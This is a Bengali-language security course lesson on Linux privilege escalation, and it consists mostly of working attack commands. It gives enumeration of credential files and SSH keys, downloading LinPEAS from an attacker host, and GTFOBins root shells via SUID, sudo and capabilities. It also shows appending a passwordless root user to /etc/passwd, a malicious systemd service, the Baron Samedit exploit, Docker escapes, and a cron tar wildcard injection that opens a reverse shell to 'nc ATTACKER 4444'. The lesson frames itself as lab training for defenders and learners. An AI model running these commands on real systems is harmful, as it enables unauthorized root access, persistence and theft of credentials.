# ক্লাস ১৮: Linux Privilege Escalation — 30+ Techniques, LinPEAS, GTFOBins 🐧

> **লেভেল:** Intermediate | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** Linux basics, ক্লাস ০৭ (Bash)

---

## 🎯 এই ক্লাসে যা শিখব

- Manual enumeration checklist
- LinPEAS / linux-exploit-suggester automation
- SUID/SGID binary exploitation
- Sudo misconfiguration (30+ GTFOBins)
- Writable /etc/passwd, shadow
- Cron job exploitation
- PATH hijacking
- Kernel exploits
- Capabilities exploitation
- Docker escape

---

## 🔍 Manual Enumeration Checklist

```bash
# ══════════════════════════════════════
# SYSTEM INFO
# ══════════════════════════════════════
uname -a          # kernel version (exploit search!)
cat /etc/os-release
cat /proc/version
hostname
id                # current user + groups
whoami
env               # environment variables

# ══════════════════════════════════════
# USERS ও GROUPS
# ══════════════════════════════════════
cat /etc/passwd   # all users
cat /etc/shadow   # hashes (need read permission)
cat /etc/group    # groups
w                 # who is logged in
last              # login history

# High-value users:
cat /etc/passwd | grep -v nologin | grep -v false

# ══════════════════════════════════════
# SUDO PERMISSIONS
# ══════════════════════════════════════
sudo -l           # what can current user run as root?
# Look for: (ALL : ALL) ALL = full sudo = root!
# Or specific binaries with NOPASSWD

# Sudo version:
sudo --version    # < 1.8.28 → CVE-2019-14287
                  # < 1.9.5p2 → CVE-2021-3156 (Baron Samedit!)

# ══════════════════════════════════════
# SUID/SGID BINARIES
# ══════════════════════════════════════
find / -perm -u=s -type f 2>/dev/null   # SUID
find / -perm -g=s -type f 2>/dev/null   # SGID
find / -perm /6000 -type f 2>/dev/null  # both

# ══════════════════════════════════════
# WRITABLE FILES/DIRS
# ══════════════════════════════════════
find / -writable -type f 2>/dev/null    # writable files
find / -writable -type d 2>/dev/null    # writable dirs
find / -writable ! -user $(whoami) -type f 2>/dev/null  # OTHER's writable files

# World-writable dirs:
find / -perm -0002 -type d 2>/dev/null

# ══════════════════════════════════════
# NETWORK INFO
# ══════════════════════════════════════
ifconfig / ip addr
netstat -tulpn    # listening services
netstat -an | grep ESTABLISHED
cat /etc/hosts
cat /etc/resolv.conf
route -n

# Inside services via port forward:
ssh -L 127.0.0.1:8080:127.0.0.1:80 user@TARGET

# ══════════════════════════════════════
# CRON JOBS
# ══════════════════════════════════════
crontab -l        # current user cron
cat /etc/crontab  # system cron
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.weekly/
cat /var/spool/cron/*  # all user crons

# Watch cron (pspy — no root needed!):
./pspy64           # monitor processes

# ══════════════════════════════════════
# INTERESTING FILES
# ══════════════════════════════════════
cat ~/.bash_history    # command history!
cat ~/.ssh/id_rsa      # private SSH key
cat ~/.ssh/authorized_keys
find / -name "*.conf" 2>/dev/null | xargs grep -l "password"
find / -name "wp-config.php" 2>/dev/null
find / -name ".git" -type d 2>/dev/null  # git repos
find / -name "*.bak" 2>/dev/null         # backup files
find / -name "id_rsa" 2>/dev/null        # SSH keys

# ══════════════════════════════════════
# CAPABILITIES
# ══════════════════════════════════════
getcap -r / 2>/dev/null
# cap_setuid → can set UID → privesc!
# cap_net_raw → raw packets → MITM
# cap_dac_override → read any file!
```

---

## 🤖 Automated Tools

```bash
# ══════════════════════════════════════
# LINPEAS (most comprehensive)
# ══════════════════════════════════════
# Download (if internet):
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Transfer to target:
# Attacker: python3 -m http.server 8080
# Target: wget http://ATTACKER:8080/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && /tmp/lp.sh

# Run with output:
/tmp/lp.sh 2>/dev/null | tee /tmp/lp_output.txt

# Color codes:
# RED/YELLOW = Critical (almost certain privesc!)
# YELLOW = Important
# GREEN = Interesting info

# ══════════════════════════════════════
# LINUX EXPLOIT SUGGESTER
# ══════════════════════════════════════
wget https://raw.githubusercontent.com/The-Z-Labs/linux-exploit-suggester/master/linux-exploit-suggester.sh
chmod +x linux-exploit-suggester.sh
./linux-exploit-suggester.sh
# Shows: CVEs matching current kernel

# ══════════════════════════════════════
# PSPY (process spy)
# ══════════════════════════════════════
wget https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64
chmod +x pspy64
./pspy64 -pf -i 1000  # -pf show file events, -i 1000ms interval

# Watch for:
# - Root running scripts → cron exploitation!
# - Credentials in process arguments
# - Interesting UID=0 processes
```

---

## 🔴 SUID Exploitation

```bash
# GTFOBins: gtfobins.github.io — SUID/sudo binary exploitation

# ══════════════════════════════════════
# COMMON SUID EXPLOITS
# ══════════════════════════════════════

# find (SUID)
find . -exec /bin/sh -p \; -quit
# Or:
/usr/bin/find . -exec whoami \;

# vim/vi (SUID)
vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'
# Or: vim → :!sh

# bash (SUID)
bash -p  # -p = privileged mode, respects SUID!

# cp (SUID) → overwrite /etc/passwd
cp /etc/passwd /tmp/passwd.bak
echo "hacker::0:0::/root:/bin/bash" >> /tmp/passwd  # add root user (no password)
cp /tmp/passwd /etc/passwd
su hacker

# nano (SUID) → edit /etc/passwd
nano /etc/passwd  # add root user!

# awk (SUID)
awk 'BEGIN {system("/bin/sh")}'

# less (SUID)
less /etc/passwd → !sh

# python (SUID)
python -c 'import os; os.setuid(0); os.system("/bin/sh")'
python3 -c 'import os; os.setuid(0); os.system("/bin/sh")'

# perl (SUID)
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'

# nmap (SUID, old version)
nmap --interactive → !sh

# env (SUID)
env /bin/sh -p

# tee (SUID) → write to root files
echo "hacker::0:0::/root:/bin/bash" | tee -a /etc/passwd

# openssl (SUID)
openssl enc -in /etc/shadow -out /tmp/shadow.txt  # read shadow!

# tar (SUID)
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh

# xxd (SUID)
xxd /etc/shadow | xxd -r  # read shadow

# systemctl (SUID)
# Create malicious service:
cat > /tmp/pwn.service << 'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash'
[Install]
WantedBy=multi-user.target
EOF
systemctl link /tmp/pwn.service
systemctl enable --now pwn
/tmp/bash -p  # root shell!
```

---

## 🔒 Sudo Exploitation

```bash
# sudo -l output analysis:

# Case 1: Full sudo
# (ALL : ALL) ALL → sudo su, sudo bash

# Case 2: Specific binary
# (root) NOPASSWD: /usr/bin/vim
sudo vim -c ':!/bin/bash'
sudo vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-p")'

# Case 3: Script or program
# (root) NOPASSWD: /opt/script.sh

# Case 4: Any binary with argument wildcard
# (root) NOPASSWD: /usr/bin/find * → still exploitable!
sudo find . -exec /bin/sh \; -quit

# ══════════════════════════════════════
# SUDO VERSION EXPLOITS
# ══════════════════════════════════════

# CVE-2021-3156 Baron Samedit (sudo < 1.9.5p2):
# Heap overflow → root!
git clone https://github.com/blasty/CVE-2021-3156
cd CVE-2021-3156 && make
./sudo-hax-me-a-sandwich 0  # or 1, 2 depending on version

# CVE-2019-14287 (sudo 1.8.x):
# -u#-1 runs as root!
sudo -u#-1 /bin/bash  # if user can run bash
```

---

## ⏰ Cron Job Exploitation

```bash
# If root's cron runs writable script:

# ══════════════════════════════════════
# METHOD 1: Overwrite script
# ══════════════════════════════════════
# Cron: */5 * * * * root /opt/backup.sh
ls -la /opt/backup.sh  # check permissions

# If writable:
echo '#!/bin/bash' > /opt/backup.sh
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /opt/backup.sh
# Wait for cron to run...
/tmp/bash -p  # root!

# ══════════════════════════════════════
# METHOD 2: Path hijacking in cron
# ══════════════════════════════════════
# /etc/crontab:
# PATH=/home/user:/usr/local/sbin:/usr/local/bin:/usr/bin:/bin
# */1 * * * * root script.sh  (no full path!)

# Create malicious script in /home/user (first in PATH):
echo '#!/bin/bash' > /home/user/script.sh
echo 'chmod +s /bin/bash' >> /home/user/script.sh
chmod +x /home/user/script.sh
# → cron runs YOUR script as root!

# ══════════════════════════════════════
# METHOD 3: Wildcard injection
# ══════════════════════════════════════
# Cron: tar -czf /backup/all.tar.gz /var/www/*
# → wildcard expands to filenames
# Create files that look like tar arguments:

cd /var/www
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER 4444 >/tmp/f" > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > "--checkpoint=1"
# When tar runs: --checkpoint=1 and --checkpoint-action=exec=sh shell.sh treated as args!
```

---

## 🌍 PATH Hijacking

```bash
# If sudo/SUID binary calls command without full path:

# Example SUID binary calls "service mysql start":
strings /usr/bin/systemctl | grep service  # check
# → calls "service" without full path

# If /tmp (or any dir before /usr/bin in PATH) is in PATH:
# OR if PATH can be modified

export PATH=/tmp:$PATH
echo '#!/bin/bash' > /tmp/service
echo '/bin/bash' >> /tmp/service
chmod +x /tmp/service
# Run the SUID binary → it calls /tmp/service → bash!

# Common scripts to create:
# "service", "curl", "wget", "python", "python3"
```

---

## 🐳 Docker Escape

```bash
# If you're inside a Docker container:

# Check: are we in container?
cat /proc/1/cgroup | grep docker       # docker path
ls /.dockerenv                          # file exists in containers
hostname                               # usually random hash

# ══════════════════════════════════════
# METHOD 1: Docker socket
# ══════════════════════════════════════
ls -la /var/run/docker.sock   # accessible?
# If yes → create privileged container!

docker run -v /:/mnt --rm -it ubuntu chroot /mnt bash
# → Full host filesystem accessible!

# ══════════════════════════════════════
# METHOD 2: Privileged container
# ══════════════════════════════════════
# If container runs with --privileged flag:
fdisk -l                              # see host disks
mkdir /mnt/host_disk
mount /dev/sda1 /mnt/host_disk        # mount host disk
chroot /mnt/host_disk bash            # escape!

# Check if privileged:
cat /proc/self/status | grep CapEff
# Non-zero complex values = privileged/with capabilities

# ══════════════════════════════════════
# METHOD 3: Capabilities
# ══════════════════════════════════════
capsh --print  # show capabilities
# cap_sys_admin → mount → escape
# cap_sys_ptrace → trace host processes
```

---

## 🔑 /etc/passwd Writable

```bash
# If /etc/passwd is writable → add root user!

# Check:
ls -la /etc/passwd  # -rw-rw-r-- or similar

# Add new root user (no password):
echo "hacker::0:0:hacker:/root:/bin/bash" >> /etc/passwd
su hacker   # → root!

# With password:
openssl passwd -1 -salt salt password123
# $1$salt$xxxx...
echo "hacker:$1\$salt\$xxxx...:0:0:hacker:/root:/bin/bash" >> /etc/passwd
su hacker   # enter password123

# Full /etc/shadow write:
echo "hacker:$(openssl passwd -1 password):18000:0:99999:7:::" >> /etc/shadow
# (if shadow is also writable)
```

---

## 💡 Capabilities Exploitation

```bash
# Linux capabilities — fine-grained privilege

# Find binaries with capabilities:
getcap -r / 2>/dev/null
# /usr/bin/python3 = cap_setuid+ep   ← DANGEROUS!
# /usr/bin/vim = cap_dac_override+ep  ← Can read any file!
# /usr/bin/tar = cap_dac_read_search  ← Read shadow!

# cap_setuid exploitation:
# /usr/bin/python3 = cap_setuid+ep
python3 -c "import os; os.setuid(0); os.system('/bin/bash')"

# cap_dac_override (write any file):
# /usr/sbin/openssl = cap_dac_override+ep
echo -e "hacker::0:0::/root:/bin/bash" | openssl tee -a /etc/passwd

# cap_net_raw (capture packets):
/usr/sbin/tcpdump -i eth0  # without sudo!
```

---

## ✅ চেকলিস্ট

- [ ] Manual enumeration checklist complete করেছি
- [ ] LinPEAS রান করে critical findings identify করেছি
- [ ] SUID binary থেকে root পেয়েছি (GTFOBins)
- [ ] sudo -l vulnerability exploit করেছি
- [ ] Cron job writable script exploit করেছি
- [ ] PATH hijacking করেছি
- [ ] Kernel exploit সফলভাবে রান করেছি (lab)
- [ ] Docker escape করেছি (if applicable)
- [ ] TryHackMe/HackTheBox Linux privesc box complete করেছি
